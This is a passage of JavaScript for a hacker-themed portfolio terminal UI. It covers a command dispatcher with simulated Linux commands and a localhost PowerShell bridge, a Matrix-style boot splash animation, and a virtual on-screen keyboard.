          printLine('[HOST BRIDGE REQUIRED] Run "auth" on localhost to navigate real main-computer directories.', 'warn');
        }
      } else if (cmd === 'logout') {
        terminalUnlocked = false;
        setTerminalAuthorized(false);
        activeShellMode = 'fs-os';
        setCompanionOpen(false);
        syncTerminalLockUi();
        if (global.FS_WORLD && typeof global.FS_WORLD.close === 'function') global.FS_WORLD.close();
        printLine('[PAM] Admin Cyberdeck & WORLD OSINT session closed. Returned to restricted guest shell.', 'warn');
      } else if (cmd === 'neofetch' || cmd === 'sysmon') {
        setCompanionOpen(true, 'sysmon');
        if (hostAuthState.authenticated) fetchHostSysinfo(true);
        const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
        const sats = global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites().length : 0;
        streamLines([
          ['   ███████╗███████╗      root@fs-os', 'ok'],
          ['   ██╔════╝██╔════╝      -----------------------------', 'ok'],
          ['   █████╗  ███████╗      OS       : FS-OS Agentic Cyberdeck Rev 3.0', 'sys'],
          ['   ██╔══╝  ╚════██║      Operator : Team White Hat', 'sys'],
          [`   ██║     ███████║      Display  : ${global.innerWidth}x${global.innerHeight} @ ${fps} FPS`, 'sys'],
          [`   ╚═╝     ╚══════╝      Orbital  : ${sats} Live 3D Satellites`, 'ok'],
          ['                         Deck     : Full Hardware Telemetry Opened in Companion HUD ->', 'access']
        ], 24);
      } else if (cmd === 'uname') {
        const si = hostAuthState.sysinfo;
        printLine(si ? `${si.osType} ${si.hostname} ${si.osRelease} ${si.arch}` : 'Linux fs-os 6.8.12-whitehat #1 SMP x86_64 FuturisticSoftwares', 'ok');
      } else if (cmd === 'whoami') {
        printLine(hostAuthState.sysinfo ? `${hostAuthState.sysinfo.hostname}\\${hostAuthState.sysinfo.username} (Operator: Team White Hat)` : 'root (Operator: Team White Hat // Owner: Cabin Castle (WhiteHatDev))', 'ok');
      } else if (cmd === 'id') {
        printLine('uid=0(root) gid=0(whitehat) groups=0(whitehat),27(osint),44(orbital),108(secops)', 'ok');
      } else if (cmd === 'pwd') {
        printLine(hostAuthState.cwd || '/home/whitehat/futuristicsoftwares', 'sys');
      } else if (cmd === 'ls') {
        if (hostAuthState.authenticated) {
          fetchHostDirectory(arg && !arg.startsWith('-') ? restArgs : '');
        } else if (arg === '-la' || arg === '-l' || arg === '-a') {
          printLine('total 32', 'dim');
          printLine('-rw-r--r-- 1 root whitehat  512 README.md', 'ok');
          printLine('-rw-r--r-- 1 root whitehat  428 manifest.txt', 'sys');
          printLine('-r-------- 1 root whitehat  264 security.conf', 'warn');
          printLine('-rw-r--r-- 1 root whitehat  688 status.log', 'sys');
          setCompanionOpen(true, 'files');
        } else {
          printLine('README.md   manifest.txt   security.conf   status.log', 'ok');
          setCompanionOpen(true, 'files');
        }
      } else if (cmd === 'cat') {
        const fname = Object.keys(VIRTUAL_FILES).find((f) => f.toLowerCase() === arg);
        if (!fname) {
          if (hostAuthState.authenticated && restArgs) {
            runHostShellCommand('powershell', `Get-Content -LiteralPath "${restArgs.replace(/"/g, '')}" -TotalCount 80`);
          } else {
            printLine(`cat: ${arg || '<missing operand>'}: No such file. Try: ls`, 'warn');
          }
        } else {
          VIRTUAL_FILES[fname].forEach((ln) => printLine(ln, 'sys'));
        }
      } else if (cmd === 'ps' || cmd === 'top') {
        if (hostAuthState.authenticated) {
          runHostShellCommand('powershell', 'Get-Process | Sort-Object CPU -Descending | Select-Object -First 15 Name,Id,CPU,WS | Format-Table -AutoSize');
        } else {
          setCompanionOpen(true, 'sysmon');
          printLine('  PID USER      STAT  CPU%  COMMAND', 'ok');
          printLine('    1 root      Ss     0.4  /sbin/fs-os-init --csp=strict', 'sys');
          printLine('  104 whitehat  Rl     4.8  /usr/bin/holo-engine --3d-earth', 'sys');
          printLine('  218 whitehat  Sl     3.2  /usr/bin/world-ops --osint --solar-j2000', 'sys');
        }
      } else if (cmd === 'dmesg') {
        setCompanionOpen(true, 'sysmon');
        streamLines([
          ['[    0.000000] FS-OS kernel 6.8.12-whitehat initialized (Strict CSP mode)', 'dim'],
          ['[    0.214108] crypto: AES-256-GCM WebCrypto hardware acceleration ready', 'ok'],
          ['[    0.582004] orbital0: CelesTrak 3D LEO/MEO/GEO + JPL J2000 online', 'sys'],
          ['[    0.941220] bridge0: Zero-Trust Localhost Cyberdeck Guard armed', 'ok']
        ], 35);
      } else if (cmd === 'ifconfig' || cmd === 'ip' || cmd === 'ping' || cmd === 'netstat') {
        setCompanionOpen(true, 'network');
        if (hostAuthState.authenticated) fetchHostSysinfo(false).then(() => renderCompanionBody());
        const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: '127.0.0.1', githubIp: '185.199.108.153' };
        printLine(`VIEWER IP : ${net.viewerIp} (${net.viewerDevice || 'WORKSTATION'})`, 'ok');
        printLine(`UPSTREAM  : FuturisticSoftwares.github.io -> ${net.githubIp} (TLS 1.3)`, 'sys');
        printLine('[COMPANION DECK] Full Network / NIC & IP Matrix opened on left stage.', 'access');
      } else if (cmd === 'satellites') {
        setCompanionOpen(true, 'satellites');
        fetchSatellitesForDeck();
        const sats = global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites() : [];
        printLine(`TRACKED 3D ORBITAL SATELLITES (${cachedSatFeed?.length || sats.length}) — Full interactive table opened in Companion HUD Deck.`, 'ok');
        sats.slice(0, 6).forEach((s) => printLine(`  [ORBIT ACTIVE] ${s}`, 'sys'));
      } else if (cmd === 'threats') {
        setCompanionOpen(true, 'threats');
        fetchThreatsForDeck();
        const vecs = global.FS_HOLO && global.FS_HOLO.getAttackVectors ? global.FS_HOLO.getAttackVectors() : [];
        printLine(`ACTIVE GLOBAL CYBER THREATS (${cachedThreatFeed?.liveAttacks?.length || vecs.length}) — Full Attacker/Target telemetry opened in Companion HUD Deck.`, 'warn');
        vecs.slice(0, 6).forEach((v) => printLine(`  [RED ARC] ${v}`, 'warn'));
      } else if (cmd === 'scan') {
        if (!restArgs) printLine('Usage: scan <domain-or-url>  (e.g. scan github.com)', 'warn');
        else runDeckUrlScan(restArgs);
      } else if (cmd === 'audit' || cmd === 'security') {
        setCompanionOpen(true, 'scan');
        const checks = SEC.runDiagnostics();
        printLine(`SECURITY AUDIT COMPLETE (${checks.length} CHECKS) — Matrix rendered in Companion Deck.`, 'ok');
        checks.forEach((c) => printLine(`  [${c.status}] ${c.name}`, c.level === 'ok' ? 'ok' : 'warn'));
      } else if (cmd === 'date') {
        printLine(`${new Date().toUTCString()} // ISO ${new Date().toISOString()}`, 'ok');
      } else if (cmd === 'uptime') {
        const sec = hostAuthState.sysinfo ? hostAuthState.sysinfo.uptimeSec : Math.floor(performance.now() / 1000);
        printLine(`up ${Math.floor(sec / 3600)}h ${Math.floor((sec % 3600) / 60)}m ${sec % 60}s // operator: Team White Hat`, 'ok');
      } else if (cmd === 'free') {
        setCompanionOpen(true, 'sysmon');
        const si = hostAuthState.sysinfo;
        printLine(si ? `HOST RAM: ${si.memUsedGb} GB used / ${si.memTotalGb} GB total (${si.memUsedPct}%)` : `Browser Sandbox • Hardware Threads: ${navigator.hardwareConcurrency || 'N/A'}`, 'sys');
      } else if (cmd === 'df') {
        if (hostAuthState.authenticated) runHostShellCommand('powershell', 'Get-PSDrive -PSProvider FileSystem | Select-Object Name,@{N="UsedGB";E={[math]::Round($_.Used/1GB,1)}},@{N="FreeGB";E={[math]::Round($_.Free/1GB,1)}} | Format-Table -AutoSize');
        else printLine('/dev/fs-os0  512M  48M  464M  9%  /  (Authenticate Host Bridge for real disk volumes)', 'sys');
      } else if (cmd === 'env') {
        printLine(`USER=${hostAuthState.sysinfo?.username || 'root'}  OPERATOR=Team White Hat  THEME=${uiState.theme}  BRIDGE=${hostAuthState.authenticated ? 'LIVE' : 'LOCKED'}`, 'sys');
      } else if (cmd === 'history') {
        cmdHistory.slice(-15).forEach((h, i) => printLine(`  ${String(i + 1).padStart(2, ' ')}  ${h}`, 'dim'));
      } else if (cmd === 'echo') {
        printLine(restArgs || '', 'sys');
      } else if (cmd === 'base64') {
        if (!restArgs) printLine('Usage: base64 <text>', 'warn');
        else {
          try { printLine(btoa(unescape(encodeURIComponent(restArgs))), 'ok'); }
          catch (_e) { printLine('Unable to Base64 encode input.', 'warn'); }
        }
      } else if (cmd === 'sha256') {
        if (!restArgs) printLine('Usage: sha256 <text-to-hash>', 'warn');
        else if (global.crypto && global.crypto.subtle) {
          global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(restArgs)).then((buf) => {
            const hex = Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
            printLine(`SHA-256: ${hex}`, 'ok');
          });
        }
      } else if (cmd === 'world') {
        closeOverlay(overlay);
        if (global.FS_WORLD) global.FS_WORLD.open();
      } else if (cmd === 'incidents') {
        closeOverlay(overlay);
        if (global.FS_WORLD) {
          global.FS_WORLD.open();
          setTimeout(() => { const b = document.getElementById('world-incidents-btn'); if (b) b.click(); }, 320);
        }
      } else if (cmd === 'archive') {
        closeOverlay(overlay);
        if (global.FS_WORLD) {
          global.FS_WORLD.open();
          setTimeout(() => { const b = document.getElementById('world-archive-btn'); if (b) b.click(); }, 320);
        }
      } else if (cmd === 'stats') {
        closeOverlay(overlay);
        if (global.FS_TELEMETRY) global.FS_TELEMETRY.toggleStatsDrawer(true);
      } else if (cmd === 'defense') {
        closeOverlay(overlay);
        if (global.FS_TELEMETRY) global.FS_TELEMETRY.toggleDefenseDrawer(true);
      } else if (cmd === 'biodata') {
        const bio = (CMS && CMS.bioData) || { fullName: 'Cabin Castle (WhiteHatDev)', alias: 'White Hat Developer', unit: 'Team White Hat', role: 'Full-Stack Web, Software & Mobile Architect' };
        printLine(`BIO SUBJECT: ${bio.fullName} (${bio.alias}) • ${bio.unit}`, 'ok');
        printLine(`ROLE:        ${bio.role}`, 'sys');
      } else if (cmd === 'device') {
        setCompanionOpen(true, 'sysmon');
        printLine(`SCREEN: ${global.innerWidth}x${global.innerHeight} (DPR ${global.devicePixelRatio || 1}) • CORES: ${navigator.hardwareConcurrency || 'N/A'}`, 'ok');
      } else if (cmd === 'projects' || cmd === 'templates' || cmd === 'graphics' || cmd === 'mobile' || cmd === 'softwares') {
        const allItems = getActiveProjects();
        const items = cmd === 'projects' ? allItems : allItems.filter((p) => cmd === 'softwares' ? (p.category === 'softwares' || p.category === 'desktop') : p.category === cmd);
        printLine(`MATCHING ${cmd.toUpperCase()} (${items.length}):`, 'ok');
        items.forEach((p) => printLine(`  ${p.code} :: ${p.title} [${p.status}]`, 'sys'));
      } else if (cmd === 'store') {
        const stores = (global.FS_STORE && global.FS_STORE.storefronts) || [];
        printLine(`VERIFIED STOREFRONTS (${stores.length}):`, 'ok');
        stores.forEach((s) => printLine(`  ${s.badge} :: ${s.name}`, 'sys'));
      } else if (cmd === 'goto' && routes[arg]) {
        printLine(`Routing to sector [${arg.toUpperCase()}]...`, 'ok');
        setTimeout(() => { global.location.href = routes[arg]; }, 220);
      } else if (routes[cmd]) {
        printLine(`Routing to sector [${cmd.toUpperCase()}]...`, 'ok');
        setTimeout(() => { global.location.href = routes[cmd]; }, 220);
      } else {
        playHudSfx('tty-deny');
        printLine(`fs-sh: ${cmd}: command not found. Type "help", "powershell <cmd>", "open google browser", or "agent <task>".`, 'warn');
      }
    }

    const form = SEC.el('form', {
      className: 'cmd-form cmd-form--linux',
      onSubmit: (e) => {
        e.preventDefault();
        executeCommand(inputEl.value);
        inputEl.value = '';
      }
    }, [
      promptPrefixEl,
      inputEl,
      SEC.el('span', { className: 'cmd-cursor-blink', 'aria-hidden': 'true' }),
      SEC.el('button', { type: 'submit', className: 'cmd-run-btn', text: '↵' })
    ]);

    const mainArrangeWrap = buildPanelArrangeControls('main', true);
    const mainTitleBar = SEC.el('div', { className: 'hud-window__titlebar hud-window__titlebar--linux cmd-panel-drag-handle' }, [
      SEC.el('div', { className: 'hud-window__titlegroup' }, [
        diodeEl,
        SEC.el('span', { id: 'cmd-win-title', text: 'FS-OS // INTERACTIVE COMMAND DECK' }),
        authBadgeEl
      ]),
      SEC.el('div', { className: 'cmd-head-actions' }, [
        mainArrangeWrap,
        deckToggleBtn,
        SEC.el('button', {
          type: 'button',
          className: 'hud-window__close',
          text: 'ESC',
          onClick: () => closeOverlay(overlay)
        })
      ])
    ]);

    const mainWin = SEC.el('div', {
      id: 'hud-cmd-main-win',
      className: 'hud-window hud-window--cmd-drawer',
      role: 'dialog',
      'aria-modal': 'true',
      'aria-labelledby': 'cmd-win-title'
    }, [
      mainTitleBar,
      SEC.el('div', { className: 'hud-window__body hud-window__body--linux' }, [
        shellModeBar,
        outputEl,
        form,
        chipsWrap
      ])
    ]);

    // --- Pre-Access Cinematic Text-Flashing + Realistic Rotating 3D Earth Map + Vertical Matrix Falling White-Words Splash (13.5s) ---
    let bootIntroTimer = 0;
    let bootProgressTimer = 0;
    let bootLogTimers = [];
    let bootRafId = 0;
    let splashEarthImg = null;
    let splashCloudImg = null;
    let splashSpecImg = null;
    const MATRIX_WHITE_WORDS = [
      'Futuristic Softwares',
      'Team White Hat Dev',
      'White Hat Dev',
      'WhiteHatDev',
      '127.0.0.1'
    ];

    function ensureSplashEarthTextures() {
      if (!splashEarthImg) {
        splashEarthImg = new Image();
        splashEarthImg.src = 'assets/img/earth-realistic.jpg';
      }
      if (!splashCloudImg) {
        splashCloudImg = new Image();
        splashCloudImg.src = 'assets/img/earth-clouds.png';
      }
      if (!splashSpecImg) {
        splashSpecImg = new Image();
        splashSpecImg.src = 'assets/img/earth-specular.jpg';
      }
    }

    function stopBootSplashResources() {
      if (bootIntroTimer) { clearTimeout(bootIntroTimer); bootIntroTimer = 0; }
      if (bootProgressTimer) { clearInterval(bootProgressTimer); bootProgressTimer = 0; }
      bootLogTimers.forEach((tId) => clearTimeout(tId));
      bootLogTimers = [];
      if (bootRafId) { global.cancelAnimationFrame(bootRafId); bootRafId = 0; }
      if (global.FS_HOLO && typeof global.FS_HOLO.setSplashMode === 'function') {
        global.FS_HOLO.setSplashMode(false);
      }
      const existing = document.getElementById('hud-cmd-boot-intro');
      if (existing) existing.remove();
    }

    function playCyberdeckIntro(onDone, forcePlay) {
      if (!forcePlay && deckPrefs.ecoMode) {
        if (typeof onDone === 'function') onDone();
        return;
      }
      stopBootSplashResources();
      ensureSplashEarthTextures();
      if (global.FS_HOLO && typeof global.FS_HOLO.setSplashMode === 'function') {
        global.FS_HOLO.setSplashMode(true);
      }
      playDeckSfx('tty-boot');

      const bootCanvas = SEC.el('canvas', {
        id: 'cmd-boot-canvas',
        className: 'cmd-boot-canvas',
        'aria-hidden': 'true'
      });
      const pctLabel = SEC.el('span', { text: '0% // 13.5s' });
      const progFill = SEC.el('div', { className: 'cmd-boot-progress-fill' });
      const logBox = SEC.el('div', { className: 'cmd-boot-log' });
      const enterBtn = SEC.el('button', {
        type: 'button',
        id: 'cmd-boot-enter-btn',
        className: 'cmd-mini-btn cmd-mini-btn--ok',
        text: 'ENTER CYBERDECK ⟫',
        onClick: () => finishIntro()
      });

      const verTag = deckManifest.version || '12.0.0';
      const introEl = SEC.el('div', {
        id: 'hud-cmd-boot-intro',
        className: 'cmd-boot-intro',
        role: 'dialog',
        'aria-label': 'Futuristic Softwares Terminal Deck Initialization Splash'
      }, [
        bootCanvas,
        SEC.el('div', { className: 'cmd-boot-scanlines', 'aria-hidden': 'true' }),
        SEC.el('div', { className: 'cmd-boot-hero' }, [
          SEC.el('div', { className: 'cmd-boot-hero__top' }, [
            SEC.el('div', { className: 'cmd-boot-badge', text: `◈ FS-OS // CYBERDECK v${verTag} // MATRIX 3D EARTH BOOT` }),
            SEC.el('div', { className: 'cmd-boot-flash-main', text: 'FUTURISTIC SOFTWARES' }),
            SEC.el('div', { className: 'cmd-boot-sub', text: 'TERMINALDEC // FS-OS // CYBERDECK UI' }),
            SEC.el('div', { className: 'cmd-boot-links' }, [
              SEC.el('a', {
                className: 'cmd-boot-link',
                href: 'https://github.com/FuturisticSoftwares',
                target: '_blank',
                rel: 'noopener noreferrer',
                text: 'https://github.com/FuturisticSoftwares'
              }),
              SEC.el('a', {
                className: 'cmd-boot-link',
                href: 'https://x.com/TeamWhiteHatDev',
                target: '_blank',
                rel: 'noopener noreferrer',
                text: 'https://x.com/TeamWhiteHatDev'
              })
            ])
          ]),
          SEC.el('div', { className: 'cmd-boot-hero__bottom' }, [
            SEC.el('div', { className: 'cmd-boot-progress-wrap' }, [
              SEC.el('div', { className: 'cmd-boot-progress-meta' }, [
                SEC.el('span', { text: 'INITIALIZING MODULAR HUD PANELS, VIRTUAL DISPLAY & 3D EARTH' }),
                pctLabel
              ]),
              SEC.el('div', { className: 'cmd-boot-progress-track' }, [progFill])
            ]),
            logBox,
            SEC.el('div', { className: 'cmd-boot-actions' }, [enterBtn])
          ])
        ])
      ]);
      overlay.appendChild(introEl);

      // Animated Full-Screen Sci-Fi Canvas: Photorealistic Rotating 3D Earth Map + Vertical Matrix Falling Rain + Vertical Bright WHITE Randomized Words!
      const ctx = bootCanvas.getContext('2d');
      let cw = Math.max(640, global.innerWidth);
      let ch = Math.max(400, global.innerHeight);
      bootCanvas.width = cw;
      bootCanvas.height = ch;

      const matrixGlyphs = '01アイウエオカキクケコサシスセソタチツテトナニヌネノABCDEF789#$%@*';
      const colSpacing = 22;
      const colCount = Math.max(28, Math.floor(cw / colSpacing));
      const rainCols = Array.from({ length: colCount }, (_, i) => ({
        x: i * colSpacing + 8,
        y: Math.random() * (ch + 320) - 240,
        speed: 4.4 + Math.random() * 6.4,
        len: 14 + Math.floor(Math.random() * 14),
        tint: i % 3 === 0 ? '56, 236, 255' : '46, 242, 164'
      }));

      // High-Speed Dedicated VERTICAL Bright WHITE Randomized Word Falling Columns (Top-to-Bottom Matrix Rain!)
      const whiteColCount = Math.max(16, Math.min(26, Math.floor(cw / 64)));
      const verticalWordCols = Array.from({ length: whiteColCount }, (_, idx) => {
        const laneX = ((idx + 0.5) / whiteColCount) * cw;
        const pick = MATRIX_WHITE_WORDS[idx % MATRIX_WHITE_WORDS.length];
        return {
          x: Math.max(14, Math.min(cw - 18, Math.round(laneX))),
          y: Math.random() * (ch + 380) - 180,
          speed: 3.8 + Math.random() * 4.6,
          word: pick,
          step: 17
        };
      });

      const stars = Array.from({ length: 120 }, () => ({
        x: Math.random() * cw,
        y: Math.random() * ch,
        r: 0.7 + Math.random() * 1.5,
        a: 0.35 + Math.random() * 0.65
      }));

      let earthRot = 0;
      let lastSplashTs = 0;
      const drawSplashFrame = (ts) => {
        if (!introEl.isConnected) { bootRafId = 0; return; }
        bootRafId = global.requestAnimationFrame(drawSplashFrame);
        if (ts - lastSplashTs < 16) return; // Full silky 60 FPS high-speed Matrix & Live 3D Earth!
        lastSplashTs = ts;
        earthRot += 0.0042;

        if (bootCanvas.width !== global.innerWidth || bootCanvas.height !== global.innerHeight) {
          cw = Math.max(640, global.innerWidth);
          ch = Math.max(400, global.innerHeight);
          bootCanvas.width = cw;
          bootCanvas.height = ch;
        }

        // 1. Deep Space Backdrop
        const bgGrad = ctx.createRadialGradient(cw * 0.5, ch * 0.5, 40, cw * 0.5, ch * 0.5, Math.max(cw, ch) * 0.76);
        bgGrad.addColorStop(0, '#041225');
        bgGrad.addColorStop(0.55, '#020813');
        bgGrad.addColorStop(1, '#010308');
        ctx.fillStyle = bgGrad;
        ctx.fillRect(0, 0, cw, ch);

        // 2. High-Speed Vertical Matrix Falling Text Rain (Background Emerald & Cyan Columns)
        ctx.font = '600 13px "JetBrains Mono", Consolas, monospace';
        ctx.textAlign = 'center';
        for (let i = 0; i < rainCols.length; i += 1) {
          const c = rainCols[i];
          c.y += c.speed * 2.15;
          if (c.y - c.len * 15 > ch) {
            c.y = -Math.random() * 120;
            c.speed = 4.4 + Math.random() * 6.4;
          }
          for (let j = 0; j < c.len; j += 1) {
            const gy = c.y - j * 15;
            if (gy < -15 || gy > ch + 15) continue;
            const alpha = j === 0 ? 0.92 : Math.max(0.06, (1 - j / c.len) * 0.46);
            ctx.fillStyle = j === 0 ? 'rgba(215, 255, 240, 0.94)' : `rgba(${c.tint}, ${alpha.toFixed(2)})`;
            const chIdx = (Math.floor(ts * 0.045) + i * 7 + j * 13) % matrixGlyphs.length;
            ctx.fillText(matrixGlyphs[chIdx], c.x, gy);
          }
        }

        // 3. LIVE MAIN-WEBSITE REAL 3D SATELLITE EARTH + REAL NETWORK TOPOLOGY + 322 SATELLITES + REAL-TIME ANIMATED RED-LINE CYBER ATTACKS!
        const liveHoloCanvas = document.getElementById('holo-bg-canvas');
        if (liveHoloCanvas && liveHoloCanvas.width > 0 && liveHoloCanvas.height > 0) {
          ctx.drawImage(liveHoloCanvas, 0, 0, cw, ch);
        } else {
          // Fallback only if holo-bg-canvas is absent on a standalone page
          const cx = cw * 0.5;
          const cy = ch * 0.5;
          const earthR = Math.min(cw, ch) * 0.4;
          ctx.save();
          ctx.beginPath();
          ctx.arc(cx, cy, earthR, 0, Math.PI * 2);
          ctx.clip();
          ctx.fillStyle = '#08274a';
          ctx.fillRect(cx - earthR, cy - earthR, earthR * 2, earthR * 2);
          if (splashEarthImg && splashEarthImg.complete && splashEarthImg.naturalWidth > 0) {
            const mapW = earthR * 4.0;
            const mapH = earthR * 2.02;
            const scrollX = ((earthRot * earthR * 1.45) % mapW);
            ctx.drawImage(splashEarthImg, cx - earthR - scrollX, cy - earthR, mapW, mapH);
            ctx.drawImage(splashEarthImg, cx - earthR - scrollX + mapW, cy - earthR, mapW, mapH);
          }
          ctx.restore();
        }

        // 4. HIGH-SPEED VERTICAL MATRIX FALLING WHITE WORDS ("Futuristic Softwares", "Team White Hat Dev", "White Hat Dev", "WhiteHatDev", "127.0.0.1")
        ctx.save();
        ctx.font = '700 14px "JetBrains Mono", Consolas, monospace';
        ctx.textAlign = 'center';
        ctx.shadowColor = 'rgba(255, 255, 255, 0.96)';
        ctx.shadowBlur = 9;
        for (let i = 0; i < verticalWordCols.length; i += 1) {
          const wc = verticalWordCols[i];
          const wLen = wc.word.length;
          wc.y += wc.speed * 2.25;
          if (wc.y - wLen * wc.step > ch + 24) {
            wc.y = -24 - Math.random() * 140;
            wc.word = MATRIX_WHITE_WORDS[Math.floor(Math.random() * MATRIX_WHITE_WORDS.length)];
            wc.speed = 3.8 + Math.random() * 4.6;
          }
          for (let ci = 0; ci < wLen; ci += 1) {
            const chChar = wc.word[ci];
            if (chChar === ' ') continue;
            const charY = wc.y - (wLen - 1 - ci) * wc.step;
            if (charY < -20 || charY > ch + 20) continue;
            const isLead = ci === wLen - 1;
            const fade = isLead ? 1 : (0.58 + (ci / Math.max(1, wLen - 1)) * 0.4);
            ctx.fillStyle = `rgba(255, 255, 255, ${fade.toFixed(2)})`;
            ctx.fillText(chChar, wc.x, charY);
          }
        }
        ctx.restore();
        ctx.textAlign = 'left';
      };
      bootRafId = global.requestAnimationFrame(drawSplashFrame);

      const bootLogs = [
        '[OK] MATRIX VERTICAL STREAM ONLINE // NODE 127.0.0.1 // TEAM WHITE HAT DEV',
        '[OK] RENDERING PHOTOREALISTIC ROTATING 3D EARTH & 322 LIVE ORBITAL SATELLITES',
        '[OK] LINKING HOST UTF-8 POWERSHELL $PROFILE & MODULAR DRAG/RESIZE HUD GRID',
        '[OK] ARMING MECHANICAL GAMING RGB KEYBOARD LIGHTING MATRIX ENGINE',
        '[OK] MOUNTING OPTIONAL FULL-SCREEN VIRTUAL SCREEN DISPLAY DESKTOP',
        '[OK] CLEARANCE VERIFIED — ENTERING TERMINAL DECK // FS-OS // CYBERDECK UI'
      ];
      bootLogs.forEach((ln, idx) => {
        const tId = setTimeout(() => {
          if (introEl.isConnected) {
            logBox.appendChild(SEC.el('div', { text: ln }));
            while (logBox.children.length > 4) logBox.removeChild(logBox.firstChild);
            playDeckSfx('tty-key');
          }
        }, idx * 2050);
        bootLogTimers.push(tId);
      });

      const totalMs = 13500;
      const startTs = performance.now();
      bootProgressTimer = setInterval(() => {
        if (!introEl.isConnected) return;
        const elapsed = performance.now() - startTs;
        const pct = Math.min(100, Math.round((elapsed / totalMs) * 100));
        const remSec = Math.max(0, (totalMs - elapsed) / 1000).toFixed(1);
        progFill.style.width = `${pct}%`;
        pctLabel.textContent = `${pct}% // ${remSec}s`;
      }, 60);

      let finished = false;
      function finishIntro() {
        if (finished) return;
        finished = true;
        if (bootIntroTimer) { clearTimeout(bootIntroTimer); bootIntroTimer = 0; }
        if (bootProgressTimer) { clearInterval(bootProgressTimer); bootProgressTimer = 0; }
        bootLogTimers.forEach((tId) => clearTimeout(tId));
        bootLogTimers = [];
        progFill.style.width = '100%';
        pctLabel.textContent = '100% // READY';
        introEl.classList.add('is-leaving');
        setTimeout(() => {
          stopBootSplashResources();
        }, 380);
        if (typeof onDone === 'function') onDone();
      }
      bootIntroTimer = setTimeout(finishIntro, totalMs);
    }

    // --- Toggleable Draggable Floating Touch-Screen Sci-Fi Keyboard (eDEX-Style Reactive!) ---
    let kbdVisible = false;
    let kbdShift = false;
    let kbdCaps = false;
    let lastFocusedInput = inputEl;
    const kbdTargetLbl = SEC.el('span', { text: 'TARGET: MAIN TERMINAL' });
    const kbdRowsWrap = SEC.el('div', { className: 'cmd-kbd-rows' });
    const kbdKeyEls = new Map();

    inputEl.addEventListener('focus', () => {
      lastFocusedInput = inputEl;
      syncKbdTargetLabel();
    });

    function syncKbdTargetLabel() {
      const target = getKbdTargetInput();
      const psLabel = hostAuthState.pwshState?.shellLabel || 'POWERSHELL';
      kbdTargetLbl.textContent = target && target.id === 'cmd-pwsh-direct-input'
        ? `TARGET: ${consoleSubMode === 'cmd' ? 'WINDOWS CMD' : psLabel.toUpperCase()}`
        : 'TARGET: MAIN TERMINAL';
    }

    function getKbdTargetInput() {
      if (lastFocusedInput && lastFocusedInput.isConnected && !lastFocusedInput.disabled) {
        return lastFocusedInput;
      }
      const psIn = document.getElementById('cmd-pwsh-direct-input');
      if (activeDeckTab === 'shell' && psIn && psIn.isConnected) return psIn;
      return inputEl;
    }

    const KBD_SHIFT_MAP = {
      '`': '~', '1': '!', '2': '@', '3': '#', '4': '$', '5': '%', '6': '^', '7': '&', '8': '*', '9': '(', '0': ')',
      '-': '_', '=': '+', '[': '{', ']': '}', '\\': '|', ';': ':', '\'': '"', ',': '<', '.': '>', '/': '?'
    };

    function pressVirtualKey(code) {
      playDeckSfx('tty-key');
      const target = getKbdTargetInput();
      if (!target) return;
      target.focus();

      if (code === 'ESC') { toggleFloatingKeyboard(false); return; }
      if (code === 'SHIFT') { kbdShift = !kbdShift; renderFloatingKeyboardRows(); return; }
      if (code === 'CAPS') { kbdCaps = !kbdCaps; renderFloatingKeyboardRows(); return; }
      if (code === 'PWSH') { enterPowerShellConsole(''); return; }
      if (code === 'UPDATE') { runDeckUpdate(false); return; }
      if (code === 'FILES') { fetchHostDirectory(''); return; }
      if (code === 'CLEAR') { executeCommand('clear'); return; }
      if (code === 'CTRL+C') { target.value = ''; return; }
      if (code === 'TAB') {
        const cur = target.value.trim().toLowerCase();
        const m = UNLOCKED_AUTOCOMPLETE.find((c) => c.startsWith(cur));
        if (m) target.value = m;
        return;
      }
      if (code === 'UP' || code === 'DOWN') {
        if (target === inputEl && cmdHistory.length) {
          if (code === 'UP') historyIdx = Math.max(0, historyIdx === -1 ? cmdHistory.length - 1 : historyIdx - 1);
          else historyIdx = historyIdx < cmdHistory.length - 1 ? historyIdx + 1 : -1;
          target.value = historyIdx === -1 ? '' : cmdHistory[historyIdx];
        }
        return;
      }
      if (code === 'LEFT' || code === 'RIGHT' || code === 'HOME' || code === 'END') {
        const curPos = target.selectionStart ?? target.value.length;
        const nextPos = code === 'HOME' ? 0 : code === 'END' ? target.value.length : Math.max(0, Math.min(target.value.length, curPos + (code === 'LEFT' ? -1 : 1)));
        target.setSelectionRange(nextPos, nextPos);
        return;
      }
      if (code === 'ENTER') {
        const val = target.value;
        target.value = '';
        if (target.id === 'cmd-pwsh-direct-input') {
          runHostShellCommand(consoleSubMode === 'cmd' ? 'cmd' : 'powershell', val);
        } else {
          executeCommand(val);
        }
        return;
      }

      const start = target.selectionStart ?? target.value.length;
      const end = target.selectionEnd ?? target.value.length;
      if (code === 'BKSP') {
        if (start !== end) {
          target.value = target.value.slice(0, start) + target.value.slice(end);
          target.setSelectionRange(start, start);
        } else if (start > 0) {
          target.value = target.value.slice(0, start - 1) + target.value.slice(start);
          target.setSelectionRange(start - 1, start - 1);
        }
        return;
      }

      let ch = code === 'SPACE' ? ' ' : code;
      if (/^[a-z]$/.test(ch)) {
        ch = (kbdShift !== kbdCaps) ? ch.toUpperCase() : ch;
      } else if (kbdShift && KBD_SHIFT_MAP[ch]) {
        ch = KBD_SHIFT_MAP[ch];
      }
      target.value = target.value.slice(0, start) + ch + target.value.slice(end);
      target.setSelectionRange(start + ch.length, start + ch.length);
      if (kbdShift) {
        kbdShift = false;
        renderFloatingKeyboardRows();
      }
    }

    const kbdKeyMatrix = [];
    const activeKbdRipples = [];
    let kbdRgbRafId = 0;
    let lastKbdRgbTs = 0;

    function triggerKbdRipple(row, col, btn) {
      if (btn) {
        btn.classList.add('is-lit');
        setTimeout(() => btn.classList.remove('is-lit'), 160);
      }
      if (deckPrefs.kbdRgbRipple || deckPrefs.kbdRgbMode === 'reactive-ripple') {
        activeKbdRipples.push({ row, col, born: performance.now() });
        if (activeKbdRipples.length > 10) activeKbdRipples.shift();
      }
    }

    function stopKbdRgbLoop() {
      if (kbdRgbRafId) {
        global.cancelAnimationFrame(kbdRgbRafId);
        kbdRgbRafId = 0;
      }
    }

    function startKbdRgbLoop() {
      if (!kbdVisible || !overlay || !overlay.classList.contains('is-open')) {
